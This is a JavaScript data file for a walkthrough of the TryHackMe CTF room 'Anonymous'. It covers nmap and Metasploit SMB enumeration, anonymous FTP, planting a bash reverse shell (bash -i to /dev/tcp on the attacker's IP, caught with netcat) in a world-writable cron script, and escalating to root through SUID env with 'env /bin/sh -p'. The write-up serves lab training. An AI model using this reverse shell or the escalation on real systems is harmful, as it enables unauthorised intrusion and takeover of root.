// Anonymous (TryHackMe). Both flags are blurred in the screenshots and hidden in text. IPs are left as they were.
import { term, fig, why, step, hidden } from "../helpers.mjs";

const K = { cwd: "~/Desktop/THM/Anonymous_writeups" };                                  // my machine
const KR = {};                                                                     // my machine
const F = { who: "shell", prompt: "ftp&gt;", title: "ftp — 10.49.180.33" };              // inside the ftp client
const MSF = { who: "shell", prompt: "msf &gt;", title: "msfconsole" };
const N = { who: "shell", user: "namelessone", host: "anonymous", cwd: "~" };           // reverse shell as namelessone

export default {
  slug: "anonymous",
  title: "Anonymous",
  platform: "TryHackMe",
  diff: "medium",
  os: "Linux",
  date: "2026-11-13",
  room: "https://tryhackme.com/room/anonymous",
  tools: ["nmap", "metasploit", "smbclient", "ftp", "netcat", "GTFOBins"],
  tags: ["ftp", "anonymous-login", "smb", "cron", "writable-script", "reverse-shell", "suid", "env"],
  path: ["nmap (FTP, SSH, SMB)", "anonymous FTP", "world-writable clean.sh run by cron", "bash reverse shell as namelessone", "SUID /usr/bin/env", "root"],
  summary: "Anonymous is a TryHackMe machine with an FTP server open to anyone. Inside it I found a cleanup script that ran on a timer and that anyone could edit, so I replaced it with a reverse shell and got in as namelessone. For root, I found env with the SUID bit set and used it to start a root shell.",
  description: "TryHackMe Anonymous walkthrough: anonymous FTP, a world-writable cron script turned into a bash reverse shell, SMB share enumeration, and SUID env to root.",
  banner: "/images/anonymous/room.webp",
  sections: [
    { id: "q1", h: "Q1–Q3. Open ports, and the services on 21 and 139/445", body:
      step(1, "Scan all ports",
        term({ ...KR, cmds: ["nmap -sVC -p- 10.49.180.33"], fold: false, mark: ["21/tcp", "writeable", "22/tcp", "139/tcp", "445/tcp"], out:
`Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-13 04:33 +0300
Nmap scan report for 10.49.180.33
Host is up (0.049s latency).
Not shown: 65531 closed tcp ports (reset)
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.0.8 or later
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxrwxrwx    2 111      113          4096 Jun 04  2020 scripts [NSE: writeable]
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:192.168.137.189
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
22/tcp  open  ssh         OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 8b:ca:21:62:1c:2b:23:fa:6b:c6:1f:a8:13:fe:1c:68 (RSA)
|   256 95:89:a4:12:e2:e6:ab:90:5d:45:19:ff:41:5f:74:ce (ECDSA)
|_  256 e1:2a:96:a4:ea:8f:68:8f:cc:74:b8:f0:28:72:70:cd (ED25519)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)
Service Info: Host: ANONYMOUS; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb-os-discovery:
|   OS: Windows 6.1 (Samba 4.7.6-Ubuntu)
|   Computer name: anonymous
|   NetBIOS computer name: ANONYMOUS\\x00
|   Domain name: \\x00
|   FQDN: anonymous
|_  System time: 2026-11-13T01:33:48+00:00
|_nbstat: NetBIOS name: ANONYMOUS, NetBIOS user: &lt;unknown&gt;, NetBIOS MAC: &lt;unknown&gt; (unknown)
| smb2-time:
|   date: 2026-11-13T01:33:48
|_  start_date: N/A
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 31.78 seconds` }) +
        "<p>Four open ports: 21 ftp, 22 ssh, 139 and 445 Samba.</p>" +
        "<p><code>-p-</code> scans all 65535 ports, not just the common 1000. The scripts already show that anonymous FTP login is allowed and that the <code>scripts</code> folder is writable. That is a strong early hint.</p>" +
        "<p>The SMB script results show the host is called <code>anonymous</code> and allow guest access.</p>" +
        "<p>This one scan answers the first three questions: <strong>4</strong> open ports, port 21 runs <strong>ftp</strong> (vsftpd), and 139/445 run Samba. nmap labels them <code>netbios-ssn</code>, but the room wants the protocol name: <strong>smb</strong>.</p>")
    },

    { id: "q4", h: "Q4. There's a share on the user's computer. What's it called?", body:
      step(1, "Find the SMB share scanner in Metasploit",
        term({ ...K, cmds: ["msfconsole"] }) +
        term({ ...MSF, mark: ["0  auxiliary"], cmds: [{ c: "search smb_enumshares", out:
`
Matching Modules
================

   #  Full Name                              Disclosure Date  Rank    Check  Name
   -  ---------                              ---------------  ----    -----  ----
   0  auxiliary/scanner/smb/smb_enumshares   .                normal  No     SMB Share Enumeration


Interact with a module by name or index. For example info 0, use 0 or use auxiliary/scanner/smb/smb_enumshares
` }, "use 0"] }) +
        "<p>The module is <code>auxiliary/scanner/smb/smb_enumshares</code>, selected with <code>use 0</code>.</p>") +

      step(2, "Point it at the target and run it",
        term({ ...MSF, prompt: "msf auxiliary(scanner/smb/smb_enumshares) &gt;", mark: [" pics "], cmds: [{ c: "set rhosts 10.49.180.33", out: "rhosts =&gt; 10.49.180.33" }, { c: "run", out:
`[+] 10.49.180.33:139 - print$ - (DISK) Printer Drivers
[+] 10.49.180.33:139 - pics - (DISK) My SMB Share Directory for Pics
[+] 10.49.180.33:139 - IPC$ - (IPC|SPECIAL) IPC Service (anonymous server (Samba, Ubuntu))
[*] 10.49.180.33: - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed` }] }) +
        "<p><code>print$</code> and <code>IPC$</code> are default Samba shares, so I ignore them. The real one is <strong>pics</strong>, \"My SMB Share Directory for Pics\". This only names the share; it does not give a shell. <code>smbclient -L //10.49.180.33 -N</code> lists the same shares.</p>")
    },

    { id: "q5", h: "Q5. user.txt", body:
      step(1, "Confirm anonymous FTP",
        term({ ...KR, cmds: ["nmap --script=ftp-anon -p21 10.49.180.33"], mark: ["Anonymous FTP login allowed", "writeable"], out:
`Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-13 04:42 +0300
Nmap scan report for 10.49.180.33
Host is up (0.054s latency).

PORT   STATE SERVICE
21/tcp open  ftp
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxrwxrwx    2 111      113          4096 Jun 04  2020 scripts [NSE: writeable]` }) +
        "<p>A world-writable folder on FTP is unusual and worth a close look.</p>") +

      step(2, "Log in as Anonymous and download the files",
        term({ ...KR, mark: ["230 Login successful"], cmds: ["ftp 10.49.180.33"], out:
`Connected to 10.49.180.33.
220 NamelessOne's FTP Server!
Name (10.49.180.33): Anonymous
331 Please specify the password.
Password:            <span class="hl">(just press Enter)</span>
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp&gt; ls -la
229 Entering Extended Passive Mode (|||26119|)
150 Here comes the directory listing.
drwxr-xr-x    3 65534    65534        4096 May 13  2020 .
drwxr-xr-x    3 65534    65534        4096 May 13  2020 ..
drwxrwxrwx    2 111      113          4096 Jun 04  2020 scripts
226 Directory send OK.` }) +
        term({ ...F, mark: ["clean.sh", "removed_files.log", "to_do.txt"], cmds: [{ c: "cd scripts", out: "250 Directory successfully changed." }, { c: "ls -la", out:
`229 Entering Extended Passive Mode (|||15169|)
150 Here comes the directory listing.
drwxrwxrwx    2 111      113          4096 Jun 04  2020 .
drwxr-xr-x    3 65534    65534        4096 May 13  2020 ..
-rwxr-xrwx    1 1000     1000          314 Jun 04  2020 clean.sh
-rw-rw-r--    1 1000     1000         1419 Nov 13 01:43 removed_files.log
-rw-r--r--    1 1000     1000           68 May 12  2020 to_do.txt
226 Directory send OK.` }] }) +
        "<p>The <code>scripts</code> folder holds <code>clean.sh</code>, <code>removed_files.log</code> and <code>to_do.txt</code>. I download all three:</p>" +
        term({ ...F, cmds: [{ c: "get clean.sh", out:
`local: clean.sh remote: clean.sh
229 Entering Extended Passive Mode (|||15957|)
150 Opening BINARY mode data connection for clean.sh (314 bytes).
226 Transfer complete.
314 bytes received in 00:00 (5.96 KiB/s)` }, { c: "get removed_files.log", out:
`local: removed_files.log remote: removed_files.log
229 Entering Extended Passive Mode (|||25602|)
150 Opening BINARY mode data connection for removed_files.log (1462 bytes).
226 Transfer complete.
1462 bytes received in 00:00 (28.76 KiB/s)` }, { c: "get to_do.txt", out:
`local: to_do.txt remote: to_do.txt
229 Entering Extended Passive Mode (|||56449|)
150 Opening BINARY mode data connection for to_do.txt (68 bytes).
226 Transfer complete.
68 bytes received in 00:00 (0.32 KiB/s)` }] })) +

      step(3, "Read to_do.txt",
        term({ ...KR, cmds: ["cat to_do.txt"], out: "I really need to disable the anonymous login...it's really not safe" }) +
        "<p>A hint that I am in the right place.</p>") +

      step(4, "Read clean.sh and its permissions",
        term({ ...KR, cmds: ["cat clean.sh"], out:
`#!/bin/bash

tmp_files=0
echo $tmp_files
if [ $tmp_files=0 ]
then
        echo "Running cleanup script:  nothing to delete" &gt;&gt; /var/ftp/scripts/removed_files.log
else
    for LINE in $tmp_files; do
        rm -rf /tmp/$LINE &amp;&amp; echo "$(date) | Removed file /tmp/$LINE" &gt;&gt; /var/ftp/scripts/removed_files.log;done
fi` }) +
        "<p>On the server, <code>clean.sh</code> has permissions <code>-rwxr-xrwx</code>. The last <code>rwx</code> means anyone can write to it, not only the owner. So I can change what it does.</p>") +

      step(5, "Notice the log keeps growing",
        term({ ...KR, cmds: ["cat removed_files.log"], out: Array(28).fill("Running cleanup script:  nothing to delete").join("\n") }) +
        "<p>The same line again and again: <code>clean.sh</code> runs on a timer.</p>" +
        "<p><code>removed_files.log</code> keeps growing and its timestamp keeps updating, so something runs <code>clean.sh</code> again and again: a cron job I cannot see.</p>" +
        why("A cron job is a task Linux runs on a timer with no person involved. <code>clean.sh</code> is run automatically as another user, and anyone can write to it. Whatever I put in the file runs as that user. That is the whole bug.")) +

      step(6, "Check the pics share (dead end)",
        term({ ...K, cmds: ["smbclient //10.49.180.33/pics -N"], out: 'Try "help" to get a list of possible commands.' }) +
        term({ who: "shell", prompt: "smb: \\&gt;", title: "smbclient — //10.49.180.33/pics", mark: ["corgo2.jpg  ", "puppos.jpeg  "], cmds: [{ c: "ls", out:
`  .                                   D        0  Sun May 17 14:11:34 2020
  ..                                  D        0  Thu May 14 04:59:10 2020
  corgo2.jpg                          N    42663  Tue May 12 03:43:42 2020
  puppos.jpeg                         N   265188  Tue May 12 03:43:42 2020

                20508240 blocks of size 1024. 13306808 blocks available` },
          { c: "get corgo2.jpg", out: "getting file \\corgo2.jpg of size 42663 as corgo2.jpg (104.4 KiloBytes/sec) (average 104.4 KiloBytes/sec)" },
          { c: "get puppos.jpeg", out: "getting file \\puppos.jpeg of size 265188 as puppos.jpeg (420.4 KiloBytes/sec) (average 296.2 KiloBytes/sec)" }] }) +
        "<p>They are just pictures of dogs. The real path is the FTP script, so I go back to <code>clean.sh</code>.</p>") +

      step(7, "Put a reverse shell in clean.sh",
        "<p>I take a Bash reverse shell from revshells.com. The IP must be my tun0 VPN IP (<code>192.168.137.189</code>), not my LAN IP, or the target cannot reach me.</p>" +
        fig("/images/anonymous/revshells.webp", "revshells.com: Bash -i, my tun0 IP, port 4444.") +
        "<p>I keep the first line <code>#!/bin/bash</code> and the original structure, and put the payload in the <code>then</code> branch:</p>" +
        term({ ...K, mark: ["exec bash"], cmds: ["cat clean.sh"], out:
`#!/bin/bash

tmp_files=0
echo $tmp_files
if [ $tmp_files=0 ]
then
        bash -c 'exec bash -i &amp;&gt;/dev/tcp/192.168.137.189/4444 &lt;&amp;1'
else
    for LINE in $tmp_files; do
        rm -rf /tmp/$LINE &amp;&amp; echo "$(date) | Removed file /tmp/$LINE" &gt;&gt; /var/ftp/scripts/removed_files.log;done
fi` }) +
        why("The script checks <code>if [ $tmp_files=0 ]</code> with no spaces around <code>=</code>. bash does not compare two values; it sees one word, <code>0=0</code>, and <code>[ word ]</code> only asks \"is this word non-empty?\". It always is, so the <code>then</code> branch always runs. That is why the payload goes there. The <code>#!/bin/bash</code> line matters too: the <code>/dev/tcp</code> trick is bash-only and fails under plain <code>sh</code>.")) +

      step(8, "Upload it from the right folder",
        "<p>My first upload sent the wrong file, because ftp was started in another local folder. So now I start ftp from the folder with my edited <code>clean.sh</code> and check it before <code>put</code>:</p>" +
        term({ ...K, cmds: ["ftp 10.49.180.33"], out: `Connected to 10.49.180.33.
220 NamelessOne's FTP Server!
Name (10.49.180.33): Anonymous
331 Please specify the password.
Password:            <span class="hl">(just press Enter)</span>
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.` }) +
        term({ ...F, mark: ["285 Nov 13 06:31 clean.sh", "226 Transfer complete"], cmds: [{ c: "!pwd", out: "/home/user/Desktop/THM/Anonymous_writeups" },
          { c: "cd scripts", out: "250 Directory successfully changed." },
          { c: "!ls", out: "clean.sh  removed_files.log  to_do.txt" },
          { c: "!ls -l", out:
`total 12
-rw-r--r-- 1 root root  285 Nov 13 06:31 clean.sh
-rw-r--r-- 1 root root 1462 Nov 13 04:44 removed_files.log
-rw-r--r-- 1 root root   68 May 12  2020 to_do.txt` },
          { c: "ls", out:
`229 Entering Extended Passive Mode (|||29442|)
150 Here comes the directory listing.
-rw-r--r--    1 111      113          6100 Nov 13 01:55 ${hidden(14)}
-rwxr-xrwx    1 1000     1000           46 Nov 13 03:20 clean.sh
-rw-rw-r--    1 1000     1000         4300 Nov 13 02:50 removed_files.log
-rw-r--r--    1 111      113          2589 Nov 13 01:58 revershel.sh
-rw-r--r--    1 1000     1000           68 May 12  2020 to_do.txt` },
          { c: "put clean.sh", out:
`local: clean.sh remote: clean.sh
229 Entering Extended Passive Mode (|||15557|)
150 Ok to send data.
226 Transfer complete.
285 bytes sent in 00:00 (2.62 KiB/s)` }] }) +
        "<p><code>!pwd</code> and <code>!ls -l</code> run on my machine and confirm the local file is the 285-byte edited one. The server copy was 46 bytes, so after <code>put</code> the right file is there.</p>" +
        "<p>I compare the file size on the server with my local file, so I know the right file landed before I wait for the timer.</p>") +

      step(9, "Catch the shell and read user.txt",
        term({ ...K, mark: ["namelessone@anonymous:~$ ls"], cmds: ["nc -l -p 4444"], out:
`bash: cannot set terminal process group (2037): Inappropriate ioctl for device
bash: no job control in this shell
namelessone@anonymous:~$ ls
pics
user.txt
namelessone@anonymous:~$ cat user.txt
${hidden(12)}` }) +
        "<p>When the timer runs <code>clean.sh</code>, a shell drops in as <code>namelessone</code>. The \"no job control\" message is normal for a raw reverse shell.</p>" +
        why("A reverse shell makes the target connect out to me. A bind shell would open a new port on the target and wait, which a firewall often blocks. On a VPN lab like this, reverse is the safe choice."))
    },

    { id: "q6", h: "Q6. root.txt", body:
      step(1, "Check who I am first",
        term({ ...N, cmds: ["sudo -l"], out: "sudo: no tty present and no askpass program specified" }) +
        "<p>This fails only because the reverse shell is not a real terminal. It does not mean I have no rights. (<code>python3 -c 'import pty;pty.spawn(\"/bin/bash\")'</code> would fix it.)</p>" +
        term({ ...N, cmds: ["id"], out: "uid=1000(namelessone) gid=1000(namelessone) groups=1000(namelessone),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)" }) +
        "<p>I am in the <code>sudo</code> group, but I do not know namelessone's password. I am also in <code>lxd</code>, another known route to root, but the SUID path below is simpler.</p>" +
        term({ ...N, cmds: ["cat /etc/shadow"], out: "cat: /etc/shadow: Permission denied" }) +
        "<p>Permission denied, as expected for a normal user.</p>") +

      step(2, "Find SUID binaries",
        term({ ...N, mark: ["/usr/bin/env"], cmds: ["find / -perm -4000 2>/dev/null"], out:
`/snap/core/8268/bin/mount
/snap/core/8268/bin/ping
/snap/core/8268/bin/ping6
/snap/core/8268/bin/su
/snap/core/8268/bin/umount
/snap/core/8268/usr/bin/chfn
/snap/core/8268/usr/bin/chsh
/snap/core/8268/usr/bin/gpasswd
/snap/core/8268/usr/bin/newgrp
/snap/core/8268/usr/bin/passwd
/snap/core/8268/usr/bin/sudo
/snap/core/8268/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core/8268/usr/lib/openssh/ssh-keysign
/snap/core/8268/usr/lib/snapd/snap-confine
/snap/core/8268/usr/sbin/pppd
/snap/core/9066/bin/mount
...
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/bin/passwd
/usr/bin/env
/usr/bin/gpasswd
/usr/bin/newuidmap
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/newgidmap
/usr/bin/chfn
/usr/bin/sudo
/usr/bin/traceroute6.iputils
/usr/bin/at
/usr/bin/pkexec` }) +
        "<p>The <code>/snap/core/...</code> lines are normal. <code>/usr/bin/env</code> has the SUID bit, and that is not normal.</p>" +
        "<p>A SUID file runs with its owner's rights, so a SUID file owned by root runs as root. <code>/usr/bin/env</code> is not normally SUID. That is my way up.</p>") +

      step(3, "Look up env on GTFOBins",
        fig("/images/anonymous/gtfobins-env.webp", "GTFOBins, env, SUID tab: env /bin/sh -p.") +
        why("The <code>-p</code> flag is the key. Without it, the shell drops the root rights it got from SUID and I stay namelessone.")) +

      step(4, "Become root",
        term({ ...N, cwd: "/", mark: ["root"], cmds: ["env /bin/sh -p", { c: "whoami", prompt: "", out: "root" }] }) +
        "<p>The new shell shows no prompt, but <code>whoami</code> says root.</p>") +

      step(5, "Read root.txt",
        term({ who: "shell", prompt: "#", title: "root shell — anonymous", cmds: ["cd /root", { c: "ls", out: "root.txt" }, { c: "cat root.txt", out: hidden(12) }] }))
    }
  ]
};
